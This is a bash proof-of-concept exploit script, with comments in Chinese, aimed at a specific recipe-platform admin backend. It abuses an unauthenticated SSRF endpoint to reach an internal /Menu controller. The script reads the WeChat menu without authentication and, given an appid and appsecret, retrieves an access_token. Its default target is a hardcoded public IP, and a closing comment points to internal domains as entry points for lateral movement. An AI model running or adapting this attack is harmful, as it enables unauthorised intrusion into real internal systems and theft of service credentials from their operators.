#!/usr/bin/env bash
# 优获·云菜谱 系统管理后台 /Menu 控制器 未认证读取 复现
# 场景：后台只在内网可达，公网侧有未认证 SSRF（本例 KbBmb/downloadUrl，固定 GET）
# 用法: bash uhuo_menu_getmenu_unauth.sh <ssrf_base> <internal_host> [appid] [appsecret]
#   ssrf_base     例 http://47.101.41.163:8080
#   internal_host 例 172.22.43.148（后台 IP，可带 :80）
set -u
BASE="${1:-http://47.101.41.163:8080}"
INNER="${2:-172.22.43.148}"
APPID="${3:-}"
APPSECRET="${4:-}"
SSRF="$BASE/KbBmb/downloadUrl"

enc() {
  python3 - "$1" <<'PY'
import sys,json,urllib.parse
print(urllib.parse.quote(json.dumps({"url":sys.argv[1],"contentType":"text/plain","fileName":"p.txt"})))
PY
}
get() { curl -s --noproxy '*' "$SSRF?dataComnyydownload=$(enc "$1")"; }

echo "== [1] /Menu/GetMenu 未认证读公众号菜单（连发3次看稳定性）"
for i in 1 2 3; do
  echo "--- try $i"
  get "http://$INNER/Menu/GetMenu"; echo
done

echo "== [2] /Menu/GetToken 参数透传验证（微信侧报错即证明接口未鉴权）"
if [ -n "$APPID" ]; then
  echo "--- appid only (期望 errcode 41004 appsecret missing)"
  get "http://$INNER/Menu/GetToken?appid=$APPID"; echo
  if [ -n "$APPSECRET" ]; then
    echo "--- appid+appsecret (正确则返回 access_token)"
    get "http://$INNER/Menu/GetToken?appid=$APPID&appsecret=$APPSECRET"; echo
  fi
else
  echo "  (未提供 appid，跳过；appid 可从公众号/GetMenu 相关页面或前端资源中找)"
fi

echo "== [3] 边界：写操作/登录为 POST，固定 GET 的 SSRF 应为 0 字节"
for u in "/Menu/Create" "/Menu/Save" "/Menu/Delete" "/UhuoApi/ScanLoginWechat"; do
  printf '  %-28s -> ' "$u"
  curl -s --noproxy '*' -o /dev/null -w 'code:%{http_code} size:%{size_download}\n' \
    "$SSRF?dataComnyydownload=$(enc "http://$INNER$u")"
done

echo
echo "[判据] GetMenu 返回 {\"menu\":{\"button\":[...]},\"errcode\":0} => 未认证读取成立"
echo "[线索] button.url 中的内部业务域名可直接作为资产测绘/横向入口"